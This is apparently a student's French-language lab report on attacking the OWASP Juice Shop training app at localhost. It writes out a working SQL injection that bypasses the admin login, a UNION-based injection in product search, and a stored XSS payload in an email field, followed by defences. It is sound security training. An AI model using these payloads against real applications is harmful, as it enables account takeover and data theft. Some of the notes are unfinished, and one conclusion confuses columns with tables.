# Rapport  Injections SQL sur OWASP Juice Shop

**Cible :** `http://127.0.0.1:3001`
**Outils :** Burp Suite (Proxy, Repeater), navigateur (DevTools), sqlmap

---

## Mission 1  Bypass d'authentification sur le login

### 1. Interception

Requête normale capturée dans Burp :

```http
POST /rest/user/login HTTP/1.1
Host: 127.0.0.1:3001
Content-Type: application/json

{"email":"admin@test.com","password":"admin"}
```

Champs identifiés : `email` et `password`, envoyés en JSON.

### 2. Hypothèse

Le backend construit probablement une requête du type :

```sql
SELECT * FROM Users WHERE email = '<email>' AND password = '<password>'
```

### 3. Injection dans Repeater

```json
{"email":"admin@juice-sh.op'--","password":"anything"}
```

Requête SQL résultante :

```sql
SELECT * FROM Users WHERE email = 'admin@juice-sh.op'--' AND password = 'anything'
```

Le `--` commente la suite de la ligne : la vérification du mot de passe est neutralisée, seule la condition sur l'email compte.

### 4. Résultat obtenu

Réponse `200 OK` avec un token JWT valide. Le JWT décodé contient :

| Champ | Valeur |
|---|---|
| `id` | 1 |
| `email` | admin@juice-sh.op |
| `role` | admin |
| `password` | hash MD5 |

### 5. Comparaison requête normale vs requête modifiée

| | Requête normale | Requête modifiée |
|---|---|---|
| Email | `admin@test.com` | `admin@juice-sh.op'--` |
| Password | `admin` | `anything` (ignoré) |
| Réponse | `401 Unauthorized` | `200 OK` + token JWT admin |

### 6. Utilisation du token

- Injection dans le navigateur : `localStorage.setItem('token', '<jwt>')` puis reload
- Ou réutilisation en header dans Burp : `Authorization: Bearer <jwt>`
- Vérification via `GET /rest/user/whoami` avec ce header

### Captures à conserver

1. Requête normale + réponse `401`
2. Requête modifiée (email injecté) + réponse `200` avec le token
3. Preuve d'accès admin (page `/#/administration` ou `whoami`)

---

## Mission 2  Injection SQL sur la recherche de produits

### 1. Localisation de la requête

```http
GET /rest/products/search?q=pizza HTTP/1.1
Host: 127.0.0.1:3001
```

Le paramètre `q` est inséré directement dans une requête SQL côté serveur.

### 2. Provocation d'une erreur contrôlée

**Test 1**  apostrophe simple :
```
q=xyz'
```
→ `200 OK`, `data: []` (pas d'erreur visible directement)

**Test 2**  fermeture des parenthèses + `UNION SELECT` à 9 colonnes :
```
q=xyz'))+UNION+SELECT+1,2,3,4,5,6,7,8,9--+-
```
→ `500 Internal Server Error`

```json
{
  "error": {
    "message": "SQLITE_ERROR: SELECTs to the left and right of UNION do not have the same number of result columns",
    "sql": "SELECT * FROM Products WHERE ((name LIKE '%xyz')) UNION SELECT 1,2,3,4,5,6,7,8,9-- -%' OR description LIKE '%xyz')) UNION SELECT 1,2,3,4,5,6,7,8,9-- -%') AND deletedAt IS NULL) ORDER BY name"
  }
}
```

Cette erreur confirme l'injection et révèle la structure exacte de la requête : clause `WHERE` avec deux parenthèses imbriquées et deux conditions `LIKE` (`name` et `description`), d'où la nécessité de fermer ces parenthèses (`'))`) avant d'injecter le `UNION SELECT`.

### 3. Détermination du nombre exact de colonnes *(en cours)*

Méthode retenue : `ORDER BY` par dichotomie.

```
q=xyz')) ORDER BY N-- -
```

En faisant varier `N`, le dernier qui fonctionne (pas d'erreur) donne le nombre exact de colonnes. 9 n'est visiblement pas le bon nombre.

**Prochaine étape :** tester `ORDER BY 1`, `5`, `9`, `12` pour encadrer la valeur, puis construire le `UNION SELECT` final avec le bon nombre, en plaçant `email` et `password` de la table `Users` dans deux colonnes affichées comme texte (ex: `name` et `description`).

après test 9 envoie un code 500 et 12 une erreur qui précie que je ne peux  pas dépasser 10 tables je sais donc que la longeur de ma base  de donnée est de 10 tables.

### 4. Vérification avec sqlmap

la vverification avec sqlmap me confirme tout les contat que j'ai  pu  établir jusu'à maintenant j'apprend rien et je ne découvre pas de nouvelle faille depuis cette commande.

**Objectif :** vérifier que sqlmap retrouve le même type d'injection (UNION-based) et le même nombre de colonnes que le raisonnement manuel. sqlmap automatise la dichotomie mais n'ajoute rien de plus que ce qui a été fait à la main.

---

## Défenses identifiées

### Défense 1  corrige la faille

**Requêtes paramétrées (prepared statements).** L'entrée utilisateur ne doit jamais être concaténée directement dans la chaîne SQL. Avec un ORM comme Sequelize, utiliser les mécanismes natifs de paramétrage (bindings, `Op.like` avec valeur liée) plutôt que de construire la requête par concaténation de chaînes. Cela empêche structurellement l'attaquant de modifier la structure de la requête, quelle que soit l'entrée fournie.

### Défense 2  limite l'impact si la première cède

**Principe du moindre privilège** sur le compte de connexion à la base utilisé par l'application. Ce compte ne devrait avoir accès qu'aux tables et opérations strictement nécessaires (ex: `SELECT` uniquement sur `Products` pour l'endpoint de recherche), sans accès aux tables sensibles comme `Users` ni aux opérations de modification/suppression. Même si une injection réussit techniquement, la surface d'impact reste limitée.

### Remarque complémentaire

Les messages d'erreur SQL affichés en clair (comme observé ici, avec le message `SQLITE_ERROR` complet et la requête SQL exposée) facilitent grandement le travail de l'attaquant, notamment pour déduire le nombre de colonnes. En production, ces messages devraient être génériques et ne jamais révéler la structure interne de la requête.

---

## Conclusion partielle

Le raisonnement manuel permet d'expliquer précisément chaque étape de l'injection, de la confirmation de la faille jusqu'à la construction du payload `UNION`. Reste à finaliser : la détermination exacte du nombre de colonnes, l'extraction effective d'une donnée choisie, puis la comparaison avec la sortie de sqlmap.



## Misssion 3

Alors ici le but était de faires des injections XSS, le but était de crée un mail avec uninjection pour que quand l'administrateur accède a ce mail le code s'execute chez lui (voir screens) mais ce que j'ai fait c'est que j'ai crée un mail normal et la requete de création je l'ai intercepter avec Burp et modifier avec reaper, ainsi je pouvais créee un mail sans réstriction de typogaphie, une fois le mail crée, l'admin quand il se connectera au pannel le code s'executera. voilà l'injection utilisée : `"email"  :                                       "<svg onload=alert('XSS')><svg onload=alert('XSS')>@tttttttest.com"` 

c'est bien le serveur qui execute le code au chargement de la page et l'admin qui est victime de l'attaque, ici la faille porte sur le fait que le serveur quand il affiche les mail et traite les donnée, il faut qu'il traite ces donnée comme du text et pas comme des balises : `<td>{{ user.email }}</td>` est un fix. 
